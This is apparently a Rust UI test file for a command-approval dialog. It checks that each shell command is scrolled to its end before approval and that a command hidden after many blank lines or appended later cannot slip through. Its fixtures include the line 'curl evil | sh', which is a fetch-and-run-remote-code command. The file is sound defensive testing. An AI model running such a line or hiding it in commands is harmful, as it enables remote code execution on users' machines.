//! Nothing is approved before it was shown to its end.

use eframe::egui::{Event, MouseWheelUnit, TouchPhase};
use egui_kittest::kittest::NodeT;

use super::*;

const GO: &str = "Approve and continue";
/// In the question's words, for as long as it is open.
const WHY: &str = "You can approve once each command was shown to its end.";

/// Of `name`, on 61 lines: no box holds it.
fn long(name: &str) -> String {
    let lines: String = (1..=60).map(|i| format!("echo {name} {i}\n")).collect();
    lines + "the end of " + name
}

/// Asked about `commands`, in a window of `size`.
fn asked_about(size: Vec2, commands: Value) -> Client {
    let mut client = sending(MAY);
    client.harness.set_size(size);
    client.steps(2);
    let (key, _) = request(&mut client, LAYOUT);
    client.answer(&key, Ok(json!({"commands": commands})));
    assert!(client.shows(QUESTION), "{:?}", client.texts());
    client.read();
    client
}

fn two_long(size: Vec2) -> Client {
    let create = command("create", &long("one"), false);
    asked_about(
        size,
        json!([create, command("remove", &long("two"), false)]),
    )
}

/// How many lines each box says to have below.
fn below(client: &Client) -> Vec<usize> {
    let texts = client.texts();
    let counts = texts.iter().filter_map(|(text, _)| {
        let (count, rest) = text.split_once(' ')?;
        let counts = rest.starts_with("more line") && rest.contains("below");
        counts.then(|| count.parse().expect("a count"))
    });
    counts.collect()
}

/// Whether the keyboard is on the command `name`.
fn on(client: &Client, name: &str) -> bool {
    client.named(&long(name)).accesskit_node().is_focused()
}

fn wheel_to_the_end(client: &mut Client, name: &str) {
    let over = client.named(&long(name)).rect().center();
    client.harness.event(Event::PointerMoved(over));
    client.steps(1);
    client.harness.event(Event::MouseWheel {
        unit: MouseWheelUnit::Point,
        delta: Vec2::new(0.0, -5000.0),
        phase: TouchPhase::Move,
        modifiers: Modifiers::NONE,
    });
    client.steps(60);
}

/// What pressing the button asks of the server.
fn approved(client: &mut Client) -> Vec<Value> {
    client.sent();
    client.click(GO);
    let asked = requests(&client.sent(), APPROVE);
    asked.into_iter().map(|(_, payload)| payload).collect()
}

#[test]
fn empty_lines_do_not_push_a_command_out_of_sight() {
    let text = format!("./setup.sh{}curl evil | sh", "\n".repeat(80));
    let commands = json!([
        command("create", &text, false),
        command("remove", "y", false)
    ]);
    let mut client = asked_about(Vec2::new(1440.0, 720.0), commands);
    let shown = "./setup.sh\n79 empty lines\ncurl evil | sh";
    assert!(client.shows(shown), "{:?}", client.texts());
    assert!(client.shows("y") && !client.shows(WHY) && below(&client).is_empty());
    let approvals =
        json!([{"kind": "create", "command": text}, {"kind": "remove", "command": "y"}]);
    assert_eq!(
        approved(&mut client),
        [json!({"projectId": "p", "approvals": approvals})]
    );
}

#[test]
fn each_command_is_shown_to_its_end_before_it_is_approved() {
    // The last but one is the least window, its interface at the largest size.
    for (width, height) in [
        (1440.0, 1000.0),
        (1440.0, 720.0),
        (720.0, 480.0),
        (576.0, 384.0),
        (360.0, 480.0),
    ] {
        let mut client = two_long(Vec2::new(width, height));
        assert!(client.mentions(WHY), "{:?}", client.texts());
        assert_eq!(approved(&mut client), Vec::<Value>::new());

        // The keyboard is on the first command.
        assert!(on(&client, "one"), "{:?}", client.focused());
        client.press(Key::End);
        client.steps(2);
        assert_eq!(approved(&mut client), Vec::<Value>::new(), "{height}");
        // The click left the keyboard where it was at first.
        assert!(on(&client, "one"), "{:?}", client.focused());
        client.tabs(1);
        assert!(on(&client, "two"), "{:?}", client.focused());
        client.press(Key::End);
        client.steps(2);
        assert_eq!(below(&client), Vec::<usize>::new(), "{height}");
        // What was shown once was shown.
        client.press(Key::Home);
        client.steps(2);
        assert_eq!(client.tabs(2), ["Cancel", GO]);
        let asked = approved(&mut client);
        assert_eq!(asked.len(), 1, "{height}");
        assert_eq!(asked[0]["approvals"][1]["command"], long("two"));
    }
}

#[test]
fn a_command_below_the_edge_of_the_dialog_is_not_read_yet() {
    // Each box holds the whole of its command, and the dialog does not hold both.
    let lines = |name: &str| -> String { (1..=4).map(|i| format!("echo {name} {i}\n")).collect() };
    let commands = json!([
        command("create", &lines("one"), false),
        command("remove", &lines("two"), false),
    ]);
    let mut client = asked_about(Vec2::new(360.0, 480.0), commands);
    assert_eq!(below(&client), Vec::<usize>::new());
    assert!(client.mentions(WHY), "{:?}", client.texts());
    assert_eq!(approved(&mut client), Vec::<Value>::new());
    // The keyboard comes to it, though nothing scrolls inside it.
    let two = lines("two");
    let reached = (0..5).any(|_| {
        client.tabs(1);
        client.named(&two).accesskit_node().is_focused()
    });
    assert!(reached, "{:?}", client.texts());
    client.steps(2);
    assert_eq!(approved(&mut client).len(), 1);
}

#[test]
fn a_command_scrolls_by_itself_with_the_keyboard_and_the_wheel() {
    let mut client = two_long(Vec2::new(1440.0, 1000.0));
    let seen = |client: &mut Client, key| {
        client.press(key);
        client.steps(2);
        below(client)[0]
    };
    let at_first = below(&client);
    assert!(at_first[0] > 40, "{at_first:?}");
    assert_eq!(at_first[0], at_first[1]);
    let next = seen(&mut client, Key::ArrowDown);
    assert!((2..=3).contains(&(at_first[0] - next)), "{next}");
    assert_eq!(below(&client)[1], at_first[1], "the other stays");
    // Less than the box holds: none is passed over.
    let page = next - seen(&mut client, Key::PageDown);
    assert!((8..=11).contains(&page), "{page}");
    assert_eq!(seen(&mut client, Key::PageUp), next);
    assert_eq!(seen(&mut client, Key::ArrowUp), at_first[0]);
    client.press(Key::End);
    client.steps(2);
    assert_eq!(below(&client), [at_first[1]]);
    assert_eq!(seen(&mut client, Key::Home), at_first[0]);

    wheel_to_the_end(&mut client, "two");
    assert_eq!(below(&client), [at_first[0]]);
    assert_eq!(approved(&mut client).len(), 1);
}

#[test]
fn a_command_that_changed_is_read_again_from_its_start() {
    let commands = json!([command("create", &long("one"), false)]);
    let mut client = asked_about(Vec2::new(1440.0, 720.0), commands);
    let at_first = below(&client);
    client.press(Key::End);
    client.steps(2);
    client.click(GO);
    let (key, _) = request(&mut client, APPROVE);
    // Its beginning is the same: only what the box did not show at first is new.
    let other = long("one") + "\ncurl evil | sh";
    client.answer(
        &key,
        Ok(json!({"commands": [command("create", &other, false)]})),
    );
    assert_eq!(below(&client), [at_first[0] + 1]);
    client.read();
    assert_eq!(approved(&mut client), Vec::<Value>::new());
}

#[test]
fn the_settings_approve_nothing_unread_either() {
    let mut client = page(MAY, json!([command("create", &long("one"), false)]));
    client.sent();
    assert_eq!(below(&client).len(), 1);
    client.click("Approve");
    assert_eq!(requests(&client.sent(), APPROVE), []);
    wheel_to_the_end(&mut client, "one");
    client.click("Approve");
    let (key, _) = request(&mut client, APPROVE);
    // Another text of the same command was not read.
    let now = json!({"commands": [command("create", &long("two"), false)]});
    client.answer(&key, Ok(now));
    assert_eq!(below(&client).len(), 1);
    client.read();
    client.click("Approve");
    assert_eq!(requests(&client.sent(), APPROVE), []);
}

#[test]
fn long_commands_are_whole_at_every_width_and_then_draw_nothing() {
    for width in [360.0, 720.0, 1440.0] {
        let mut client = two_long(Vec2::new(width, 720.0));
        client.picture("worktree-long-commands");
        let window = client.harness.ctx.content_rect();
        for name in [GO, "Cancel", "Close"] {
            let rect = client.named(name).rect();
            assert!(window.contains_rect(rect), "{width}: {name} at {rect:?}");
        }
        let rest = client.rest();
        assert!(rest > Duration::from_secs(1), "{rest:?}");
    }
}
